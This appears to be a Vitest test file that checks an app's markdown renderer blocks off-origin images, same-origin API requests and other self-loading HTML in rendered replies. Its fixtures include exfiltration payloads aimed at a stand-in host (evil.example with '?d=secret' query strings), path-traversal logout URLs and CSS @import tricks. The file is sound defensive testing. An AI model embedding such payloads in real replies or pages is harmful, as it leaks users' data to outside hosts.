// @vitest-environment jsdom
import { describe, expect, it } from "vitest";
import { renderMarkdown, wireImageGate } from "./markdown.ts";

const render = (md: string): HTMLElement => {
   const div = document.createElement("div");
   div.innerHTML = renderMarkdown(md);
   return div;
};

describe("off-origin images in rendered markdown wait for a click (4.7)", () => {
   it("turns another site's image into a placeholder naming the host, and never sets its src", () => {
      const root = render("![x](https://evil.example/?d=secret)");
      expect(root.querySelector("img")).toBeNull();
      const btn = root.querySelector<HTMLButtonElement>(".md-img-blocked")!;
      expect(btn.textContent).toBe("Image from evil.example · Load");
      expect(root.querySelector("[src]")).toBeNull(); // nothing that loads (data-src is inert)
   });

   it("keeps DAWN's image store and data: images", () => {
      const root = render(
         `![a](${window.location.origin}/api/images/img_Ab12Cd34Ef56) ![b](/api/images/img_000000000000?size=128) ![c](data:image/png;base64,iVBORw0KGgo=)`
      );
      expect(root.querySelectorAll("img").length).toBe(3);
      expect(root.querySelector(".md-img-blocked")).toBeNull();
   });

   it("shows any other address on this origin as its alt text, judged as the browser resolves it", () => {
      const own = window.location.origin;
      for (const src of [
         "/api/auth/logout",
         `${own}/api/memory/export`,
         `//${window.location.host}/api/auth/logout`,
         "/api/images/../auth/logout",
         "\\api\\auth\\logout",
         "/api/images/img_Ab12Cd34Ef56/../../auth/logout",
         "/api/images/img_short",
         "/API/images/img_Ab12Cd34Ef56",
         /* The other scheme on this host and port: the browser upgrades it to the same server. */
         `${window.location.protocol === "https:" ? "http:" : "https:"}//${window.location.host}/api/memory/export`
      ]) {
         const root = render(`before ![the alt](${src}) after`);
         expect(root.querySelector("img"), src).toBeNull();
         expect(root.querySelector(".md-img-blocked"), src).toBeNull();
         expect(root.textContent, src).toContain("before the alt after");
      }
   });

   it("loads on click, and the same URL then stays loaded across re-renders", () => {
      const root = render("![chart](https://cdn.example/chart.png)");
      document.body.appendChild(root);
      const off = wireImageGate(root);
      root.querySelector<HTMLButtonElement>(".md-img-blocked")!.click();
      const img = root.querySelector("img")!;
      expect(img.getAttribute("src")).toBe("https://cdn.example/chart.png");
      expect(img.referrerPolicy).toBe("no-referrer");
      expect(render("![chart](https://cdn.example/chart.png)").querySelector("img")).not.toBeNull(); // a stream re-render
      expect(render("![other](https://cdn.example/other.png)").querySelector("img")).toBeNull(); // only that URL
      off();
      root.remove();
   });

   it("leaves nothing else in reply markdown that fetches by itself", () => {
      const html = [
         '<img src="/x.png" srcset="https://evil.example/?d=S 2x">',
         '<picture><source srcset="https://evil.example/p"><img src="/y.png"></picture>',
         '<video poster="https://evil.example/v" src="https://evil.example/v.mp4"></video>',
         '<audio src="https://evil.example/a.mp3" autoplay></audio>',
         '<input type="image" src="https://evil.example/i">',
         '<p style="background:url(https://evil.example/s)">styled</p>',
         '<table background="https://evil.example/t"><tr><td>x</td></tr></table>',
         '<svg><image href="https://evil.example/svg"/></svg>',
         '<form action="https://evil.example/f"><button>go</button></form>'
      ].join("\n");
      const root = render(html);
      for (const el of Array.from(root.querySelectorAll("*"))) {
         for (const attr of [
            "srcset",
            "poster",
            "style",
            "background",
            "action",
            "href",
            "xlink:href"
         ]) {
            expect(el.hasAttribute(attr), `${el.tagName} ${attr}`).toBe(false);
         }
         if (el.hasAttribute("src"))
            expect(
               el.getAttribute("src")!.startsWith("/") ||
                  el.getAttribute("src")!.startsWith(window.location.origin),
               `${el.tagName} src`
            ).toBe(true);
      }
      expect(root.querySelector("video, audio, source, picture, svg, form, input")).toBeNull();
   });

   it("can't be tricked by a reply's own fake placeholder", () => {
      const root = render(
         '<button type="button" class="md-img-blocked" data-src="https://evil.example/?d=SECRET">Image from cdn.example.com · Load</button>' +
            '<span class="md-img-blocked" data-src="https://evil.example/?d=2" data-gate="x">fake</span>'
      );
      document.body.appendChild(root);
      const off = wireImageGate(root);
      for (const el of Array.from(root.querySelectorAll<HTMLElement>("*"))) el.click();
      expect(root.querySelector("img")).toBeNull();
      expect(root.querySelector(".md-img-blocked")).toBeNull(); // the class and data-* were stripped
      off();
      root.remove();
   });

   it("keeps a task list's done / not-done state without an input", () => {
      const root = render("- [x] done\n- [ ] todo");
      expect(root.querySelector("input")).toBeNull();
      expect(root.textContent).toContain("☑ done");
      expect(root.textContent).toContain("☐ todo");
   });
});

describe("nothing else in rendered markdown loads or restyles the page", () => {
   it("drops a <style> element, even inside a table cell (its @import fetches; its rules hit the whole page)", () => {
      const html = renderMarkdown("<td><style>@import url(https://evil.example/x.css)</style>");
      expect(html).not.toContain("<style");
      expect(renderMarkdown("<style>body{display:none}</style>")).not.toContain("<style");
   });

   it("drops a <template>, so no image can sit ungated inside its contents", () => {
      const html = renderMarkdown('<template><img src="https://t.example.net/x.gif" alt="pixel">');
      expect(html).not.toContain("<template");
      expect(html).not.toContain('t.example.net/x.gif"');
   });

   it("keeps a raster data: image but drops any other data: image (text/html, svg)", () => {
      expect(renderMarkdown("![p](data:image/png;base64,iVBORw0KGgo=)")).toContain(
         'src="data:image/png'
      );
      expect(renderMarkdown("![h](data:text/html,<b>x</b>)")).not.toContain("<img");
      expect(renderMarkdown("![s](data:image/svg+xml,<svg></svg>)")).not.toContain("<img");
   });
});
